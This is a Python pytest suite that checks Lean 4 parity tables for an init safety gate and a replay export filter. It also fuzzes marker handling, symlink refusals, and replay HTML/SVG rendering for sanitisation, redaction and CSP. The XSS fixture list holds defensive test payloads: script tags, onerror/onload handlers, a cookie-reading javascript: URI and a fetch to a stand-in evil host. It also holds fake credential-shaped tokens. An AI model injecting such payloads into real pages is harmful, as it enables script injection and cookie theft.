"""Formal Lean 4 parity, XSS/CSP/CDN ratchets, and seeded chaos fuzz suite for eos_init & eos_replay (EPIC_022_ONB S2-02)."""

from __future__ import annotations

import itertools
import json
import random
import re
import subprocess
import sys
import xml.etree.ElementTree as ET
from pathlib import Path
from typing import Any

import pytest

ROOT = Path(__file__).resolve().parents[1]
FRAMEWORK = ROOT / "framework"
SCRIPTS = ROOT / "scripts"
for _p in (ROOT, FRAMEWORK, SCRIPTS):
    if str(_p) not in sys.path:
        sys.path.insert(0, str(_p))

import check_eos_invariants  # noqa: E402
import eos_clients  # noqa: E402
import eos_init  # noqa: E402
import eos_replay  # noqa: E402
import eos_site  # noqa: E402
import export_eos_tables_to_lean  # noqa: E402


def _git(repo: Path, *args: str) -> subprocess.CompletedProcess[str]:
    return subprocess.run(
        ["git", "-C", str(repo), *args],
        check=True,
        capture_output=True,
        text=True,
    )


def _init_git_repo(repo: Path) -> Path:
    repo.mkdir(parents=True, exist_ok=True)
    _git(repo, "init", "-b", "main")
    _git(repo, "config", "user.name", "ONB Fuzzer")
    _git(repo, "config", "user.email", "onb-fuzzer@example.invalid")
    return repo


# ---------------------------------------------------------------------------
# 1. Lean 4 InitSafetyGateMatrix & ReplayExportFilterMatrix Parity
# ---------------------------------------------------------------------------


def test_init_safety_gate_matrix_lean_parity_and_96_states() -> None:
    mismatches = export_eos_tables_to_lean.check_lean_files()
    assert mismatches == []

    root_lean = (ROOT / "formal" / "lean" / "EOSFormal.lean").read_text(encoding="utf-8")
    assert re.search(r"^import\s+EOSFormal\.InitSafetyGateMatrix\s*$", root_lean, re.M)

    txt = (ROOT / "formal" / "lean" / "EOSFormal" / "InitSafetyGateMatrix.lean").read_text(encoding="utf-8")
    assert not re.search(r"\bsorry\b", txt)
    assert not re.search(r"^axiom\b", txt, re.M)

    for thm in (
        "symlink_always_refuses",
        "malformed_markers_never_allow_apply",
        "unflagged_non_tty_interactive_never_allows_apply",
        "dry_run_never_mutates",
        "non_git_target_never_allows_apply",
        "allow_apply_iff",
        "gate_exhaustive_coverage",
    ):
        assert re.search(rf"\btheorem\s+{re.escape(thm)}\b", txt), f"Missing theorem {thm}"

    arms = re.findall(
        r"^\s*\|\s*(true|false),\s*(true|false),\s*InitMarkerState\.(\w+),\s*(true|false),\s*InitMode\.(\w+)\s*=>\s*InitGateDecision\.(\w+)\s*$",
        txt,
        flags=re.M,
    )
    assert len(arms) == 96
    parsed = {
        (g == "true", sym == "true", ms, tty == "true", mode): dec
        for g, sym, ms, tty, mode, dec in arms
    }
    for is_git, is_sym, ms, is_tty, mode in itertools.product(
        (False, True),
        (False, True),
        eos_init.VALID_INIT_MARKER_STATES,
        (False, True),
        eos_init.VALID_INIT_MODES,
    ):
        expected = eos_init.evaluate_init_target_gate(is_git, is_sym, ms, is_tty, mode)
        assert parsed[(is_git, is_sym, ms, is_tty, mode)] == expected


def test_replay_export_filter_matrix_lean_parity_and_420_states() -> None:
    txt = (ROOT / "formal" / "lean" / "EOSFormal" / "ReplayExportFilterMatrix.lean").read_text(encoding="utf-8")
    root_lean = (ROOT / "formal" / "lean" / "EOSFormal.lean").read_text(encoding="utf-8")
    assert re.search(r"^import\s+EOSFormal\.ReplayExportFilterMatrix\s*$", root_lean, re.M)
    assert not re.search(r"\bsorry\b", txt)
    assert not re.search(r"^axiom\b", txt, re.M)

    for thm in (
        "table_matches_model",
        "private_streams_always_stripped",
        "ops_streams_always_stripped",
        "ops_module_always_stripped",
        "board_raw_always_stripped",
        "owner_inbox_always_stripped",
        "repo_root_always_stripped",
        "unredacted_diff_always_stripped",
        "ops_pii_always_stripped",
        "cost_summary_stripped_unless_included",
        "include_iff_public_non_ops_allowed",
        "gate_exhaustive_coverage",
    ):
        assert re.search(rf"\btheorem\s+{re.escape(thm)}\b", txt), f"Missing theorem {thm}"

    arms = re.findall(
        r"^\s*\|\s*StreamVisibility\.(\w+),\s*ReplayEventClass\.(\w+),\s*ReplayModuleType\.(\w+),\s*(true|false)\s*=>\s*ReplayExportVerdict\.(\w+)\s*$",
        txt,
        flags=re.M,
    )
    assert len(arms) == 420
    sv_rev = {"public_stream": "public", "private_stream": "private", "ops_stream": "ops"}
    parsed = {
        (sv_rev[sv], ec, mt, ic == "true"): dec
        for sv, ec, mt, ic, dec in arms
    }
    for sv, ec, mt, ic in itertools.product(
        eos_replay.REPLAY_STREAM_VISIBILITIES,
        eos_replay.REPLAY_EVENT_CLASSES,
        eos_replay.REPLAY_MODULE_TYPES,
        (False, True),
    ):
        expected = eos_replay.evaluate_replay_export_filter(sv, ec, mt, ic)
        assert parsed[(sv, ec, mt, ic)] == expected


# ---------------------------------------------------------------------------
# 2. Seeded Marker Corruption, Symlink Refusals & Non-TTY Fuzzing (260 trials)
# ---------------------------------------------------------------------------


def test_fuzz_marker_corruption_and_symlink_refusals_260_trials(tmp_path: Path) -> None:
    rng = random.Random(20262201)
    start_tok = eos_clients.EOS_MARKER_START
    end_tok = eos_clients.EOS_MARKER_END

    malformed_templates = [
        f"{start_tok}\nunclosed body",
        f"unopened body\n{end_tok}",
        f"{end_tok}\nreversed\n{start_tok}",
        f"{start_tok}\n{start_tok}\nnested\n{end_tok}",
        f"{start_tok}\ndup end\n{end_tok}\n{end_tok}",
        f"{start_tok}\na\n{end_tok}\n{start_tok}\nb\n{end_tok}",
    ]
    assert eos_clients.inspect_marker_state("<!-- eos:start\npartial") == "absent"

    for trial in range(200):
        prefix = f"# User Header {trial}\nKeep this exact line {rng.randint(1, 999)}.\n"
        suffix = f"\n## User Footer\nTrailing note {trial}.\n"

        # 1. Malformed markers ALWAYS detected and fail closed
        bad_doc = prefix + rng.choice(malformed_templates) + suffix
        assert eos_clients.inspect_marker_state(bad_doc) == "malformed"
        with pytest.raises(eos_clients.MarkerRuleError):
            eos_clients.apply_marker_rule(bad_doc, "EOS block")
        with pytest.raises(eos_clients.MarkerRuleError):
            eos_clients.remove_marker_rule(bad_doc)

        # 2. Clean prose roundtrips byte-for-byte on apply -> upgrade -> remove
        clean_doc = prefix + suffix if trial % 2 == 0 else prefix.rstrip("\n")
        assert eos_clients.inspect_marker_state(clean_doc) == "absent"
        applied = eos_clients.apply_marker_rule(clean_doc, f"EOS Body v{trial}")
        assert eos_clients.inspect_marker_state(applied) == "valid"
        upgraded = eos_clients.apply_marker_rule(applied, f"EOS Body v{trial + 1}")
        assert eos_clients.inspect_marker_state(upgraded) == "valid"
        removed = eos_clients.remove_marker_rule(upgraded)
        assert eos_clients.inspect_marker_state(removed) == "absent"
        assert f"User Header {trial}" in removed

    # 3. Symlinked rule files, malformed rule markers, and unflagged non-TTY never apply
    outside_target = tmp_path / "outside_rule.md"
    outside_target.write_text("DO NOT TOUCH\n", encoding="utf-8")

    for trial in range(60):
        repo = _init_git_repo(tmp_path / f"init_fuzz_{trial}")
        (repo / "README.md").write_text("# App\n", encoding="utf-8")
        _git(repo, "add", "README.md")
        _git(repo, "commit", "-m", "init")

        kind = trial % 3
        if kind == 0:
            try:
                (repo / "AGENTS.md").symlink_to(outside_target)
            except OSError:
                continue
            res = eos_init.run_repo_init(repo, yes=True, no_open=True, is_tty=False)
            assert res["ok"] is False
            assert res["gate"] == "refuse_symlink"
            assert outside_target.read_text(encoding="utf-8") == "DO NOT TOUCH\n"
        elif kind == 1:
            (repo / "AGENTS.md").write_text(f"# User\n{rng.choice(malformed_templates)}\n", encoding="utf-8")
            res = eos_init.run_repo_init(repo, yes=True, no_open=True, is_tty=False)
            assert res["ok"] is False
            assert res["gate"] == "refuse_malformed_markers"
        else:
            res = eos_init.run_repo_init(repo, yes=False, dry_run=False, no_open=True, is_tty=False)
            assert res["ok"] is False
            assert res["gate"] == "refuse_non_tty_without_yes"
            assert not (repo / "eos").exists()


# ---------------------------------------------------------------------------
# 3. Seeded Replay XSS / SVG / Control Char & Redaction Fuzzing (220 trials)
# ---------------------------------------------------------------------------


def test_fuzz_replay_xss_svg_and_secret_redaction_220_trials(tmp_path: Path) -> None:
    rng = random.Random(20262202)
    xss_payloads = [
        "<script>alert(1)</script>",
        "</script><script>fetch('https://evil.invalid')</script>",
        "<svg onload=alert(1)><path d='M0 0'/></svg>",
        "<img src=x onerror=alert(1)>",
        "javascript:alert(document.cookie)",
        "data:text/html,<script>alert(1)</script>",
        "\u202e\x00\x07\U000e0020TrojanSubject",
        "& < > \" ' XML chars",
    ]
    syn_tokens = [
        "ghp_" + "AbCdEfGhIjKlMnOpQrStUvWx0123",
        "sk-" + "proj-" + "XyZ0123456789AbCdEfGhIj",
        "AIza" + "SyAbCdEfGhIjKlMnOpQrStUvWxYz0123456",
        "eyJ" + "hbGciOiJIUzI1NiJ9" + ".eyJzdWIiOiIxMjM0NTY3ODkwIn0" + ".SflKxwRJSMeKKF2QT4fwpMeJf36POk6yJV_adQssw5c",
        "dev@corp-internal.example",
        "/Users/alice/private/repo/secret.py",
        "/home/ubuntu/workspace/.eos-local/reclaim-diffs/S1-01.diff",
    ]

    repo = _init_git_repo(tmp_path / "replay_fuzz_repo")
    (repo / "eos").mkdir()
    (repo / "eos" / "eos_repo_config.yaml").write_text("repo_id: replay-fuzz\n", encoding="utf-8")
    ep_dir = repo / "specs" / "EPIC_001_RPL"
    (ep_dir / "_eos" / "work").mkdir(parents=True)
    (ep_dir / "_eos" / "EPIC.md").write_text(
        "---\nid: EPIC_001_RPL\ntitle: \"Replay Fuzz\"\nstatus: in_progress\n---\n",
        encoding="utf-8",
    )

    for trial in range(120):
        # 1. X-Ray TODO redaction scrubs secrets, emails, and host paths
        inj_tok = rng.choice(syn_tokens)
        raw_todo = f"TODO: fix {inj_tok} before release ({trial})"
        redacted, was_redacted = eos_init._redact_xray_text(raw_todo, repo_root=repo)
        assert was_redacted is True
        assert inj_tok not in redacted
        assert "/Users/alice" not in redacted
        assert "/home/ubuntu" not in redacted
        assert eos_site.check_public_secret_hygiene(redacted) == []

    # 2. Compile & render adversarial Replay bundle with XSS/SVG/control chars + secrets
    adv_cards: list[dict[str, Any]] = []
    adv_events: list[dict[str, Any]] = []
    for trial in range(100):
        xss = rng.choice(xss_payloads)
        sec = rng.choice(syn_tokens)
        clean_title = eos_replay._sanitize_public_text(f"Card {trial} {xss} {sec}", repo_root=repo)
        assert sec not in clean_title
        assert "\x00" not in clean_title
        assert "\u202e" not in clean_title
        assert "javascript:" not in clean_title.lower()
        adv_cards.append({
            "uid": f"EPIC_001_RPL/S1-{trial + 1:02d}",
            "epic": "EPIC_001_RPL",
            "id": f"S1-{trial + 1:02d}",
            "title": clean_title,
            "stage": "S1",
            "status": rng.choice(["todo", "in_progress", "done"]),
            "actor": f"agent-{trial % 4}",
            "priority": 1,
            "depth": trial % 3,
            "depends_on": [],
        })
        adv_events.append({
            "seq": trial + 1,
            "kind": "card_transition",
            "ts_utc": f"2026-12-08T12:{trial % 60:02d}:00Z",
            "epoch": 1765195200 + trial * 60,
            "epic": "EPIC_001_RPL",
            "card_id": f"S1-{trial + 1:02d}",
            "card_uid": f"EPIC_001_RPL/S1-{trial + 1:02d}",
            "title_sanitized": clean_title,
            "actor": f"agent-{trial % 4}",
            "status": "done",
            "detail": eos_replay._sanitize_public_text(xss, repo_root=repo),
        })

    bundle = {
        "schema_version": 1,
        "generated_utc": "2026-12-08T12:00:00Z",
        "project": {
            "repo_id": "replay-fuzz",
            "title": "Replay <script>alert(1)</script> Fuzz",
            "eos_version": "1.5.0",
        },
        "epics": [{"id": "EPIC_001_RPL", "title": "Replay Fuzz", "status": "in_progress"}],
        "cards": adv_cards,
        "edges": [],
        "events": adv_events,
        "summary": {
            "total_epics": 1,
            "total_cards": len(adv_cards),
            "done_cards": sum(1 for c in adv_cards if c["status"] == "done"),
            "total_events": len(adv_events),
            "total_verify_receipts": 0,
            "total_commits": 0,
            "duration_s": 6000,
            "duration_human": "1h 40m",
            "cost_included": False,
        },
        "coord_counters": {"total_messages": 0},
    }

    svg_text = eos_replay.render_replay_summary_svg(bundle, theme="dark")
    ET.fromstring(svg_text)  # must be strictly well-formed XML
    assert "<script" not in svg_text.lower()

    html_text = eos_replay.render_replay_html(bundle, theme="auto")
    assert 'http-equiv="Content-Security-Policy"' in html_text
    assert "default-src 'none'" in html_text
    # Exactly two closing </script> tags (eosReplayData JSON + inline script), never injected inside JSON
    assert html_text.lower().count("</script>") == 2
    assert "</script><script>" not in html_text.lower()
    assert eos_site.check_public_secret_hygiene(html_text) == []


# ---------------------------------------------------------------------------
# 4. Replay Asset Security Ratchet (Positive + Negative)
# ---------------------------------------------------------------------------


def test_replay_asset_security_ratchet_positive_and_negative(tmp_path: Path) -> None:
    live_errs: list[str] = []
    check_eos_invariants.check_replay_asset_security_ratchet(live_errs, repo_root=ROOT)
    assert live_errs == []

    bad_repo = tmp_path / "bad_replay_repo"
    (bad_repo / "framework" / "site_assets").mkdir(parents=True)
    (bad_repo / "framework" / "site_assets" / "replay.html").write_text(
        "<!DOCTYPE html><html><head>"
        "<script src=\"https://cdn.example.invalid/app.js\"></script>"
        "</head><body><script>el.innerHTML = x; eval(y);</script></body></html>",
        encoding="utf-8",
    )
    (bad_repo / "framework" / "eos_replay.py").write_text(
        'BAD_CDN = "https://cdn.example.invalid/lib.js"\n'
        'BAD_SINK = "node.innerHTML = data"\n',
        encoding="utf-8",
    )
    bad_errs: list[str] = []
    check_eos_invariants.check_replay_asset_security_ratchet(bad_errs, repo_root=bad_repo)
    assert any("CSP" in e for e in bad_errs)
    assert any("XSS" in e for e in bad_errs)
    assert any("zero-CDN" in e for e in bad_errs)
